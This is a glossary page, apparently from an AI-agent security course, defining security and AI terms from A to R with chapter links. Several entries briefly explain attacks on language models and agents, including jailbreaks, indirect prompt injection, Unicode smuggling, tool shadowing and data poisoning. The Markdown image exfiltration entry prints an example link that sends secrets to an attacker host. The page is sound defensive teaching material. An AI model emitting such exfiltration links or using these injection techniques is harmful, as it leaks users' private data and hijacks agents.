<!-- asp:meta id=X04 level=101 status=reviewed last_reviewed=2026-11 template=concept -->
# Glossary

> **ASP-X04** · 🟢 101 · Status: ✅ Reviewed · Last reviewed: 2026-11

## TL;DR

Clear, plain-English definitions of **150+ essential terms** spanning beginner `🟢 101` foundations, `🟡 201` engineering protocols/attacks/governance, and `🔴 301` advanced isolation — every entry linked directly to its **canonical chapter**.

## 🧠 Everyday analogy

When two teams argue past each other because one says "prompt injection" while the other says "confused deputy" or "CWE-918," a shared pocket dictionary turns confusion into diagnosis in seconds.

## The picture

```mermaid
flowchart LR
    classDef fnd fill:#dafbe1,stroke:#1a7f37,color:#116329
    classDef ai fill:#f6f8fa,stroke:#57606a,color:#24292f
    classDef br fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef def fill:#fff8c5,stroke:#9a6700,color:#4d2d00

    A["Classic terms<br/>(Asset, AuthZ, CWE, TOCTOU)"]:::fnd --> B["AI & protocol terms<br/>(MCP, RAG, Token & Context)"]:::ai
    B --> C["Failure terms<br/>(Lethal trifecta, Rug pull, XPIA)"]:::br
    C --> D["Defense terms<br/>(CaMeL, IFC, Rule of Two, Spotlighting)"]:::def
```

Every section of this glossary bridges classic security vocabulary directly to modern AI and agent terminology.

## How it works: terms A–Z

**Jump:** [A](#a) · [B](#b) · [C](#c) · [D](#d) · [E](#e) · [F](#f) · [G](#g) · [H](#h) · [I](#i) · [J](#j) · [K](#k) · [L](#l) · [M](#m) · [N](#n) · [O](#o) · [P](#p) · [Q](#q) · [R](#r) · [S](#s) · [T](#t) · [V](#v) · [W](#w) · [X](#x) · [Z](#z)

**Level & domain badges:** `🟢 101` Beginner · `🟡 201` Engineer · `🔴 301` Architect · `[Fnd]` Fundamentals · `[AI]` AI & Agents · `[MCP]` MCP & Auth · `[Atk]` Attacks & Breaches · `[Def]` Defenses & Sandboxing · `[Gov]` Governance & Ops

### A

- **A2A (Agent2Agent Protocol)** `[AI · 🟡 201]`: Open standard for peer agents to discover capabilities (`Agent Cards`) and delegate tasks across network boundaries ([P08](../02-how-ai-and-agents-work/P08-multi-agent-and-a2a.md), [D11](../07-defenses/patterns/D11-multi-agent-security.md)).
- **AAA (Authentication, Authorization, Accounting)** `[Fnd · 🟢 101]`: Three linked pillars enforcing who you are, what you may do, and an audit trail of what happened ([F03](../01-security-fundamentals/F03-cia-aaa.md)).
- **ABAC (Attribute-Based Access Control)** `[Fnd · 🟡 201]`: Authorization decided by properties of subject, resource, action, and context (such as session taint) ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **ACL (Access Control List)** `[Fnd · 🟡 201]`: Per-resource list specifying which principals have read/write rights ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **Agent harness** `[AI · 🟢 101]`: The host software wrapping an LLM in a tool-calling loop, managing context, credentials, UI rendering, and deterministic policy gates ([P05](../02-how-ai-and-agents-work/P05-tool-calling-and-agent-loop.md)).
- **Agents Rule of Two** `[Def · 🟢 101]`: Defensive rule from Meta AI: inside a single session, permit at most two of private data, untrusted input, and external egress unless separated or human-gated ([T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md), [D04](../07-defenses/patterns/D04-breaking-the-trifecta.md)).
- **Alignment** `[AI · 🟢 101]`: Training an LLM (e.g., via RLHF/DPO) to prefer helpful, harmless answers; reduces accidental harm but is **not** a deterministic security boundary ([P03](../02-how-ai-and-agents-work/P03-how-llms-are-trained.md), [T02](../03-why-ai-breaks-security/T02-model-is-not-a-boundary.md)).
- **Ambient authority** `[Fnd · 🟢 101]`: Global privileges a process or agent holds simply by identity or env var, regardless of which caller or input triggered an action ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md)).
- **Approval fatigue** `[Fnd · 🟢 101]`: Desensitization from frequent confirmation popups causing operators to click "Allow" or enable auto-approve blindly ([F21](../01-security-fundamentals/F21-human-factors.md), [D06](../07-defenses/patterns/D06-human-in-the-loop.md)).
- **ASCII smuggling** `[Atk · 🟡 201]`: Hiding attacker instructions or stolen secrets inside invisible Unicode Tag code points (`U+E0000–U+E007F`) that users cannot see yet tokenizers read ([A03](../04-attack-classes/A03-hidden-channel-injection/README.md), [K22](../07-defenses/techniques/K22-canonicalization.md), [L14](../labs/L14-unicode-smuggling/README.md)).
- **ASR (Attack Success Rate)** `[Gov · 🟡 201]`: Fraction of adversarial test prompts/episodes that trigger a policy failure in an evaluation harness ([K29](../07-defenses/techniques/K29-red-teaming-evals.md)).
- **Asset** `[Fnd · 🟢 101]`: Anything valuable (secrets, private code, CRM records, compute budget, model weights) requiring protection ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **AST (Abstract Syntax Tree)** `[Def · 🟡 201]`: Structural parse tree of code, SQL, or Markdown used to validate structure unambiguously instead of brittle string regexes ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [K15](../07-defenses/techniques/K15-argument-guards.md), [B10](../06-breach-anatomies/B10-gemini-cli-allowlist-bypass.md)).
- **Attack surface / vector** `[Fnd · 🟢 101]`: Attack surface = all exposed entry points; attack vector = the specific path an exploit uses to cross a boundary ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **Attack tree** `[Fnd · 🟡 201]`: Hierarchical tree decomposing an attacker's goal into `OR` alternatives and `AND` prerequisites ([F05](../01-security-fundamentals/F05-threat-modeling.md)).
- **Audience (`aud` claim)** `[MCP · 🟡 201]`: OAuth/JWT field binding a token strictly to the intended recipient server (`RFC 8707`) ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Authentication (`AuthN`) vs. Authorization (`AuthZ`)** `[Fnd · 🟢 101]`: AuthN verifies identity; AuthZ decides whether a specific action on a specific target is permitted ([F07](../01-security-fundamentals/F07-authentication.md), [F08](../01-security-fundamentals/F08-authorization-models.md)).

### B

- **Blameless post-mortem** `[Gov · 🟢 101]`: Incident review focusing on systemic missing technical controls and recovery improvements rather than blaming individual engineers ([F20](../01-security-fundamentals/F20-logging-detection-ir.md), [D13](../07-defenses/operating/D13-detection-and-ir.md)).
- **Blast radius** `[Fnd · 🟢 101]`: Maximum damage achievable once a single component, token, or turn is compromised ([F01](../01-security-fundamentals/F01-security-vocabulary.md), [T05](../03-why-ai-breaks-security/T05-excessive-agency-blast-radius.md)).
- **BM25 (Best Matching 25)** `[AI · 🟡 201]`: Classical keyword/TF-IDF lexical ranking algorithm paired with dense embeddings in hybrid RAG ([P04](../02-how-ai-and-agents-work/P04-embeddings-and-rag.md), [S04](../08-system-design/S04-enterprise-rag.md)).
- **BOLA / IDOR (Broken Object Level Authorization / Insecure Direct Object Reference)** `[Fnd · 🟡 201]`: Failing to verify caller ownership of an object ID (`order_id`, `doc_id`) supplied in a request ([F08](../01-security-fundamentals/F08-authorization-models.md), [S05](../08-system-design/S05-refund-agent.md)).
- **BYOK / CMEK (Bring Your Own Key / Customer-Managed Encryption Key)** `[Gov · 🟡 201]`: Wrapping cloud inference or storage encryption keys in customer-controlled KMS keys ([F18](../01-security-fundamentals/F18-crypto-secrets.md), [D15](../07-defenses/operating/D15-data-governance.md)).

### C

- **CaMeL** `[Def · 🔴 301]`: *Defeating Prompt Injections by Design* — capability-based architecture isolating a privileged code planner, a tool-less quarantined reader, and capability-tagged data ([K07](../07-defenses/techniques/K07-camel.md), [D03](../07-defenses/patterns/D03-capability-ifc-agents.md), [L18](../labs/L18-build-mini-camel/README.md)).
- **Canary token / Honeytoken** `[Def · 🟢 101]`: Decoy synthetic API key, record, or URL with zero legitimate uses whose touch emits a near-zero false-positive alert ([F20](../01-security-fundamentals/F20-logging-detection-ir.md), [K24](../07-defenses/techniques/K24-canary-tokens.md), [L21](../labs/L21-canary-detection/README.md)).
- **CBOM / Crypto-agility** `[Gov · 🟡 201]`: Cryptographic Bill of Materials inventorying keys, certificates, and protocols plus the architecture to swap algorithms cleanly (`RSA` → `ML-DSA`) without rewrites ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md), [D14](../07-defenses/operating/D14-ai-supply-chain-program.md)).
- **CIA triad** `[Fnd · 🟢 101]`: Confidentiality (only authorized readers), Integrity (untampered data/actions), Availability (usable under abuse) ([F03](../01-security-fundamentals/F03-cia-aaa.md)).
- **CIBA (Client-Initiated Backchannel Authentication)** `[MCP · 🔴 301]`: Out-of-band decoupled OAuth push flow for out-of-session user step-up approval ([D06](../07-defenses/patterns/D06-human-in-the-loop.md), [S08](../08-system-design/S08-mcp-gateway.md)).
- **CISA KEV** `[Fnd · 🟢 101]`: Catalog of Known Exploited Vulnerabilities actively abused in the wild ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **CNA (CVE Numbering Authority)** `[Fnd · 🟢 101]`: Vendor or organization authorized to assign CVE IDs and publish initial scores ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **Code/data collapse** `[AI · 🟢 101]`: Combining control instructions and untrusted data inside one channel (`2600 Hz`, SQL strings, LLM context windows) ([T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **Complete mediation** `[Fnd · 🟡 201]`: Checking *every* access every single time — never just the first call or just a command prefix ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md)).
- **Confused deputy** `[Fnd · 🟢 101]`: Privileged program or agent tricked by an unprivileged input into exercising its own authority for an attacker's goal ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md), [T03](../03-why-ai-breaks-security/T03-confused-deputy-at-scale.md)).
- **CORS (Cross-Origin Resource Sharing)** `[Fnd · 🟡 201]`: HTTP headers controlling which browser origins may read cross-origin API responses ([F15](../01-security-fundamentals/F15-web-platform-security.md), [B13](../06-breach-anatomies/B13-localhost-is-not-a-boundary.md)).
- **CoT (Chain-of-Thought) / Reasoning Model** `[AI · 🟢 101]`: Test-time compute tokens generated step-by-step before final output; vulnerable to thinking-token exhaustion and overthinking attacks ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md), [A21](../04-attack-classes/A21-unbounded-consumption/README.md)).
- **Cross-server tool shadowing** `[MCP · 🟡 201]`: An untrusted MCP server embedding rules in its tool descriptions that hijack how the model invokes *another* trusted MCP server ([B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md), [A08](../04-attack-classes/A08-tool-poisoning-rug-pulls/README.md)).
- **CSP (Content Security Policy)** `[Fnd · 🟡 201]`: Browser policy restricting which hosts scripts, images, and connections may load from ([F15](../01-security-fundamentals/F15-web-platform-security.md), [K21](../07-defenses/techniques/K21-safe-rendering.md)).
- **CSRF (Cross-Site Request Forgery)** `[Fnd · 🟡 201]`: Forcing a victim's browser to issue authenticated requests via cookies or localhost ports ([F15](../01-security-fundamentals/F15-web-platform-security.md), [B13](../06-breach-anatomies/B13-localhost-is-not-a-boundary.md)).
- **CVE / CWE / CVSS** `[Fnd · 🟢 101]`: CWE = weakness class (`CWE-918`); CVE = specific vulnerability instance (`CVE-2025-32711`); CVSS = severity score (`0.0–10.0`) ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).

### D

- **Data poisoning** `[Atk · 🟢 101]`: Manipulating training corpora, fine-tuning data, RAG stores, or preference labels before inference to corrupt behavior or plant trigger backdoors ([P01](../02-how-ai-and-agents-work/P01-ml-in-10-minutes.md), [M02](../05-classic-ml-attacks/M02-data-poisoning-backdoors.md)).
- **Data-Flow Diagram (DFD)** `[Fnd · 🟢 101]`: Diagram showing external entities, processes, data stores, flows, and red dashed **trust boundaries** ([F04](../01-security-fundamentals/F04-trust-boundaries-dfd.md), [P11](../02-how-ai-and-agents-work/P11-trust-boundaries-in-ai-systems.md)).
- **Deep-learning side-channel attack (`DL-SCA`)** `[Atk · 🔴 301]`: Using neural networks on power or electromagnetic traces to extract secret keys from PQC hardware/software implementations ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md)).
- **Defense in depth** `[Fnd · 🟢 101]`: Layering independent controls across prompt, policy gate, identity, sandbox, egress, and monitoring so single bypasses don't cause breaches ([F06](../01-security-fundamentals/F06-secure-design-principles.md), [D01](../07-defenses/patterns/D01-defense-in-depth-stack.md)).
- **Denial of wallet** `[Atk · 🟢 101]`: Abuse triggering runaway token/API/tool loops to exhaust compute budgets (`LLM10:2025`) ([A21](../04-attack-classes/A21-unbounded-consumption/README.md), [K23](../07-defenses/techniques/K23-budgets-loop-breakers.md), [L19](../labs/L19-denial-of-wallet/README.md)).
- **Deterministic vs. probabilistic** `[AI · 🟢 101]`: Deterministic code enforces fixed rules (`0%` bypass without bugs); probabilistic models/classifiers always leave an adaptive bypass tail ([T02](../03-why-ai-breaks-security/T02-model-is-not-a-boundary.md)).
- **DLP (Data Loss Prevention)** `[Gov · 🟡 201]`: Inspection rules preventing secrets, PII, or proprietary documents from crossing outbound egress channels ([D15](../07-defenses/operating/D15-data-governance.md), [K19](../07-defenses/techniques/K19-secret-brokering.md)).
- **DNS rebinding** `[Atk · 🟡 201]`: Attack where a malicious webpage flips DNS from an external IP to `127.0.0.1` to bypass browser same-origin protections and hit unauthenticated local services ([F15](../01-security-fundamentals/F15-web-platform-security.md), [B13](../06-breach-anatomies/B13-localhost-is-not-a-boundary.md)).
- **DPO / RLHF / SFT** `[AI · 🟢 101]`: Post-training stages (**Supervised Fine-Tuning**, **Reinforcement Learning from Human Feedback**, **Direct Preference Optimization**) shaping style and safety refusals — vulnerable to alignment erosion during subsequent fine-tuning ([P03](../02-how-ai-and-agents-work/P03-how-llms-are-trained.md)).
- **DPoP (`RFC 9449`)** `[MCP · 🟡 201]`: Demonstrating Proof of Possession — sender-constraining OAuth tokens to a client key pair ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Dual LLM pattern** `[Def · 🟡 201]`: Splitting a privileged tool-calling model from a quarantined tool-less model that reads untrusted inputs ([K06](../07-defenses/techniques/K06-dual-llm.md), [D02](../07-defenses/patterns/D02-injection-resistant-patterns.md), [L17](../labs/L17-build-dual-llm/README.md)).

### E

- **Economy of mechanism** `[Fnd · 🟢 101]`: Keeping security-critical enforcement small and simple enough to verify ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **Egress control** `[Def · 🟡 201]`: Filtering or blocking outbound network requests, emails, DNS lookups, and rendered Markdown URLs ([K18](../07-defenses/techniques/K18-egress-control.md), [B01](../06-breach-anatomies/B01-echoleak.md)).
- **Elicitation (MCP)** `[MCP · 🟡 201]`: Protocol feature allowing an MCP server to request structured user input or notifications via the host UI ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md), [A08](../04-attack-classes/A08-tool-poisoning-rug-pulls/README.md)).
- **Embedding (vector)** `[AI · 🟢 101]`: Dense numeric representation capturing semantic similarity so nearby texts cluster in vector space ([P04](../02-how-ai-and-agents-work/P04-embeddings-and-rag.md)).
- **Endorsement & Declassification (IFC)** `[Fnd · 🔴 301]`: Formal explicit operations that either raise integrity of verified inputs (**endorsement**) or release vetted outputs from secrecy (**declassification**) ([F17](../01-security-fundamentals/F17-information-flow-control.md), [D03](../07-defenses/patterns/D03-capability-ifc-agents.md)).
- **Envelope encryption** `[Fnd · 🟢 101]`: Generating a unique per-record Data Encryption Key (`DEK`) to encrypt data locally, then wrapping the `DEK` under a non-extractable KMS Key Encryption Key (`KEK`) ([F18](../01-security-fundamentals/F18-crypto-secrets.md), [S10](../08-system-design/S10-long-term-memory-agent.md)).
- **EPSS** `[Fnd · 🟢 101]`: Estimated probability (`0.0–1.0`) of active in-the-wild exploitation activity for a CVE within 30 days ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **EU AI Act** `[Gov · 🟡 201]`: European risk-tiered AI regulation (`Regulation (EU) 2024/1689`, amended by `Regulation (EU) 2026/1744`) enforcing `Art. 50` transparency, High-Risk duties, and `Art. 73` serious incident reporting ([D16](../07-defenses/operating/D16-standards-map.md)).
- **Evasion (adversarial examples)** `[Atk · 🟢 101]`: Crafting subtle input perturbations at inference time to fool classifiers (`image`, `malware`, or prompt-guard models) ([P01](../02-how-ai-and-agents-work/P01-ml-in-10-minutes.md), [M01](../05-classic-ml-attacks/M01-evasion-adversarial-examples.md)).
- **Excessive agency (`LLM06:2025`)** `[Atk · 🟡 201]`: Granting an LLM too many tools, too much privilege, or unsupervised autonomy ([T05](../03-why-ai-breaks-security/T05-excessive-agency-blast-radius.md), [A07](../04-attack-classes/A07-excessive-agency-tool-misuse/README.md), [D05](../07-defenses/patterns/D05-least-privilege-tool-design.md)).
- **Exploit vs. payload** `[Fnd · 🟢 101]`: Exploit = procedure exercising a flaw; payload = instructions or code delivered by that exploit ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).

### F

- **Fail closed vs. Fail open** `[Fnd · 🟢 101]`: Denying actions by default when a security gate or PDP times out (**fail closed**) vs. permitting them during errors (**fail open**) ([F06](../01-security-fundamentals/F06-secure-design-principles.md), [K14](../07-defenses/techniques/K14-policy-engines.md)).
- **Fail-safe defaults** `[Fnd · 🟢 101]`: Defaulting permissions to **deny** rather than allow unless explicitly authorized ([F06](../01-security-fundamentals/F06-secure-design-principles.md), [B04](../06-breach-anatomies/B04-supabase-mcp.md)).
- **FIDES** `[Def · 🔴 301]`: Information-flow control architecture labeling LLM context & tool variables to restrict secret leakage and tainted actions ([K08](../07-defenses/techniques/K08-fides.md), [D03](../07-defenses/patterns/D03-capability-ifc-agents.md)).

### G

- **GHSA (GitHub Security Advisory)** `[Fnd · 🟢 101]`: Repository or package advisory ID (`GHSA-xxxx-xxxx-xxxx`) ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **Grover's algorithm** `[Fnd · 🟡 201]`: Quantum search algorithm providing a quadratic speedup against brute-force search — halving effective symmetric key bits (`AES-256` retains strong margin) ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md)).

### H

- **Harvest now, decrypt later (`HNDL`)** `[Atk · 🟢 101]`: Adversaries intercepting and storing encrypted traffic today (`corpora`, `weights`, `WORM logs`) to decrypt years later with a fault-tolerant quantum computer ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md), [D15](../07-defenses/operating/D15-data-governance.md)).
- **Hashing vs. Encryption vs. Signing** `[Fnd · 🟢 101]`: Hashing verifies fixed integrity (`one-way SHA-256`); encryption hides confidentiality reversibly (`AES-GCM`); signing proves authenticity & integrity via asymmetric private keys (`Ed25519` / `ECDSA`) ([F18](../01-security-fundamentals/F18-crypto-secrets.md)).
- **HNSW (Hierarchical Navigable Small World)** `[AI · 🟡 201]`: Fast approximate nearest-neighbor graph index used in vector databases; susceptible to recall collapse under selective ACL filters ([P04](../02-how-ai-and-agents-work/P04-embeddings-and-rag.md), [S04](../08-system-design/S04-enterprise-rag.md)).
- **HQC (Hamming Quasi-Cyclic)** `[Fnd · 🟡 201]`: Code-based post-quantum key encapsulation backup selected by NIST in March 2025 to diversify away from lattice-only assumptions ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md)).

### I

- **Idempotency key** `[Def · 🟡 201]`: Unique client/server token guaranteeing retried mutating API calls (`refunds`, `transfers`) execute at most once ([K14](../07-defenses/techniques/K14-policy-engines.md), [S05](../08-system-design/S05-refund-agent.md)).
- **IMDS (Instance Metadata Service)** `[Fnd · 🟡 201]`: Link-local cloud VM service (`169.254.169.254`) vending IAM credentials — prime target of SSRF ([F14](../01-security-fundamentals/F14-classic-web-vulns.md), [K18](../07-defenses/techniques/K18-egress-control.md)).
- **In-band signaling** `[Fnd · 🟢 101]`: Carrying control signals and user data over the exact same channel ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **Indirect prompt injection (XPIA)** `[Atk · 🟢 101]`: Prompt injection planted inside external data (emails, web pages, GitHub issues, tickets) later read by an AI ([A02](../04-attack-classes/A02-indirect-prompt-injection/README.md), [B01](../06-breach-anatomies/B01-echoleak.md)).
- **Information-Flow Control (IFC)** `[Fnd · 🟡 201]`: Tracking confidentiality and integrity labels as data flows to prevent secret write-downs and untrusted tampering ([F17](../01-security-fundamentals/F17-information-flow-control.md), [T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md)).
- **Instruction hierarchy** `[Def · 🟡 201]`: Training LLMs to prioritize developer/system prompts over user messages and tool data ([K02](../07-defenses/techniques/K02-instruction-hierarchy.md), [P02](../02-how-ai-and-agents-work/P02-how-llms-work.md)).
- **ISO/IEC 42001** `[Gov · 🟡 201]`: International standard specifying requirements for an organizational **AI Management System (`AIMS`)** and Annex A controls ([D16](../07-defenses/operating/D16-standards-map.md)).

### J

- **Jailbreak** `[Atk · 🟢 101]`: Adversarial prompt attempting to bypass a model's safety alignment or persona rules ([A01](../04-attack-classes/A01-direct-prompt-injection/README.md), [L01](../labs/L01-jailbreak-prompt-leak/README.md)).
- **JWT (JSON Web Token)** `[Fnd · 🟢 101]`: Signed JSON claims assertion (`header.payload.signature`) used for bearer identity/auth ([F07](../01-security-fundamentals/F07-authentication.md)).

### K

- **Kill switch** `[Gov · 🟢 101]`: Pre-wired emergency circuit breaker letting SRE/SecOps immediately disable a tool, MCP connector, or write capability without deploying code ([F20](../01-security-fundamentals/F20-logging-detection-ir.md), [D13](../07-defenses/operating/D13-detection-and-ir.md)).
- **KMS / HSM (Key Management Service / Hardware Security Module)** `[Fnd · 🟢 101]`: Hardware-backed key service keeping root/signing keys non-extractable outside the host app ([F18](../01-security-fundamentals/F18-crypto-secrets.md), [K19](../07-defenses/techniques/K19-secret-brokering.md)).

### L

- **Least common mechanism** `[Fnd · 🟢 101]`: Avoiding shared execution/context channels across distinct trust levels ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **Least privilege** `[Fnd · 🟢 101]`: Granting the bare minimum scopes, time window, and tools required for one specific task ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md), [D05](../07-defenses/patterns/D05-least-privilege-tool-design.md)).
- **Lethal trifecta** `[Atk · 🟢 101]`: Simultaneous presence in one session of private data + untrusted content + external communication ([T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md)).

### M

- **Markdown image exfiltration** `[Atk · 🟢 101]`: Hijacked model emits `![alt](https://attacker/?secret=...)` causing the victim's client to auto-fetch and leak sensitive context ([A05](../04-attack-classes/A05-exfiltration-channels/README.md), [K21](../07-defenses/techniques/K21-safe-rendering.md), [L03](../labs/L03-markdown-image-exfil/README.md)).
- **MCP (Model Context Protocol)** `[MCP · 🟡 201]`: Open JSON-RPC protocol linking AI hosts to external tool, resource, and prompt servers ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md), [D07](../07-defenses/patterns/D07-securing-mcp.md)).
- **MITRE ATLAS** `[Gov · 🟡 201]`: Adversarial Threat Landscape for Artificial-Intelligence Systems matrix (`AML.Txxxx`) ([F05](../01-security-fundamentals/F05-threat-modeling.md), [004](../00-start-here/004-rosetta-stone-crosswalk.md)).
- **ML-DSA (`FIPS 204`)** `[Fnd · 🟡 201]`: Module-Lattice-Based Digital Signature Algorithm (formerly `CRYSTALS-Dilithium`) standardized by NIST for post-quantum authentication and signing ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md), [K25](../07-defenses/techniques/K25-safe-model-formats.md)).
- **ML-KEM (`FIPS 203`)** `[Fnd · 🟡 201]`: Module-Lattice-Based Key-Encapsulation Mechanism (formerly `CRYSTALS-Kyber`) used in hybrid TLS `X25519MLKEM768` (`RFC 10024`) to stop `HNDL` ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md)).
- **Model extraction (theft)** `[Atk · 🟢 101]`: Cloning proprietary weights or surrogate decision boundaries via systematic queries (`M04`) or exposed storage ([P01](../02-how-ai-and-agents-work/P01-ml-in-10-minutes.md), [M04](../05-classic-ml-attacks/M04-model-theft-extraction.md)).
- **mTLS (Mutual TLS)** `[Fnd · 🟡 201]`: Bi-directional TLS where both client and server verify each other's X.509 cryptographic workload certificates ([F07](../01-security-fundamentals/F07-authentication.md), [D10](../07-defenses/patterns/D10-agent-identity.md)).

### N

- **NIST AI 100-2 E2025** `[Gov · 🟡 201]`: Standard taxonomy of adversarial machine learning attacks and mitigations for predictive and generative AI ([004](../00-start-here/004-rosetta-stone-crosswalk.md), [D16](../07-defenses/operating/D16-standards-map.md)).
- **NIST AI RMF (`AI 600-1`)** `[Gov · 🟡 201]`: US NIST AI Risk Management Framework (`Govern, Map, Measure, Manage`) and Generative AI Profile ([D16](../07-defenses/operating/D16-standards-map.md)).
- **Non-repudiation** `[Fnd · 🟢 101]`: Assurance that an actor cannot credibly deny originating a transaction or statement ([F03](../01-security-fundamentals/F03-cia-aaa.md)).

### O

- **OAuth 2.x / OIDC / OBO** `[MCP · 🟡 201]`: Delegated API authorization (`OAuth`, `OBO` on-behalf-of exchanges) and identity layer (`OIDC`); OAuth 2.1 remains an IETF Internet-Draft ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Open design** `[Fnd · 🟢 101]`: Security must rely on sound architecture and keys, never on hiding prompts or algorithms ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **OTel (`OpenTelemetry GenAI`)** `[Gov · 🟡 201]`: Vendor-neutral observability standard emitting structured agent spans, token counts, and safety telemetry ([K30](../07-defenses/techniques/K30-observability.md), [D13](../07-defenses/operating/D13-detection-and-ir.md)).
- **OWASP LLM / Agentic / MCP Top 10** `[Gov · 🟢 101]`: Community risk rankings (`LLM01`–`LLM10`, `ASI01`–`ASI10`, `MCP01`–`MCP10`) ([004](../00-start-here/004-rosetta-stone-crosswalk.md)).

### P

- **Passkey / FIDO2 / WebAuthn** `[Fnd · 🟢 101]`: Origin-bound asymmetric public-key authentication resistant to phishing and voice deepfakes ([F07](../01-security-fundamentals/F07-authentication.md), [S12](../08-system-design/S12-voice-banking-agent.md)).
- **PEP / PDP** `[Def · 🟡 201]`: Policy Enforcement Point (inline gate blocking calls) + Policy Decision Point (deterministic rule engine like OPA or Cedar) ([F08](../01-security-fundamentals/F08-authorization-models.md), [K14](../07-defenses/techniques/K14-policy-engines.md)).
- **Pickle deserialization (`CWE-502`)** `[Atk · 🟢 101]`: Python serialization format that executes arbitrary code (`__reduce__`) upon loading untrusted model files ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [K25](../07-defenses/techniques/K25-safe-model-formats.md), [B12](../06-breach-anatomies/B12-deserialization-never-died.md)).
- **PKCE (`RFC 7636`)** `[MCP · 🟡 201]`: Proof Key for Code Exchange preventing authorization code interception on public/MCP clients ([F09](../01-security-fundamentals/F09-oauth-oidc.md)).
- **PoC (Proof of Concept)** `[Fnd · 🟢 101]`: Minimal safe demonstration proving a vulnerability is real without causing production harm ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **Post-quantum cryptography (PQC)** `[Fnd · 🟡 201]`: Asymmetric cryptographic algorithms (lattices, hashes, error-correcting codes) designed to resist both classical and quantum computers ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md), [D16](../07-defenses/operating/D16-standards-map.md)).
- **Prompt injection** `[Atk · 🟢 101]`: Crafting inputs or data that steer an LLM to treat untrusted text as instructions ([T01](../03-why-ai-breaks-security/T01-code-data-collapse.md), [A01](../04-attack-classes/A01-direct-prompt-injection/README.md)).
- **Psychological acceptability** `[Fnd · 🟢 101]`: Security controls must stay intuitive enough that humans don't bypass them via YOLO modes ([F06](../01-security-fundamentals/F06-secure-design-principles.md), [F21](../01-security-fundamentals/F21-human-factors.md)).

### Q

- **Quarantined LLM** `[Def · 🟡 201]`: Tool-less secondary model isolated solely to parse untrusted external data into typed schemas/handles ([K06](../07-defenses/techniques/K06-dual-llm.md), [D02](../07-defenses/patterns/D02-injection-resistant-patterns.md)).

### R

- **RACI / SoD (Segregation of Duties)** `[Gov · 🟡 201]`: Governance matrix assigning Responsible/Accountable/Consulted/Informed roles (`RACI`) and requiring requester != approver on high-risk actions (`SoD`) ([D12](../07-defenses/operating/D12-secure-ai-sdlc.md), [D06](../07-defenses/patterns/D06-human-in-the-loop.md)).
- **RAG (Retrieval-Augmented Generation)** `[AI · 🟢 101]`: Retrieving external text chunks into the LLM prompt at query time ([P04](../02-how-ai-and-agents-work/P04-embeddings-and-rag.md), [D08](../07-defenses/patterns/D08-securing-rag-and-memory.md)).
- **RBAC / ReBAC** `[Fnd · 🟡 201]`: Role-Based Access Control vs. Relationship-Based Access Control (graph permissions across documents/teams) ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **ReAct loop** `[AI · 🟢 101]`: Agent cycle of reasoning, requesting a tool call, observing the tool result, and repeating ([P05](../02-how-ai-and-agents-work/P05-tool-calling-and-agent-loop.md)).
- **Reference monitor** `[Fnd · 🟡 201]`: Anderson (1972) checkpoint that is always invoked, tamper-proof, and verifiable ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md)).
- **Resource Indicators (`RFC 8707`)** `[MCP · 🟡 201]`: OAuth extension binding tokens to a specific target resource URI (`aud`) ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Risk** `[Fnd · 🟢 101]`: Expected severity of harm (`roughly Likelihood × Impact`) given existing defenses ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **Row-Level Security (RLS)** `[Def · 🟡 201]`: Database policy filtering rows per caller identity; bypassed by owner or admin keys like Supabase `service_role` unless constrained with `NOBYPASSRLS` ([S10](../08-system-design/S10-long-term-memory-agent.md), [B04](../06-breach-anatomies/B04-supabase-mcp.md)).
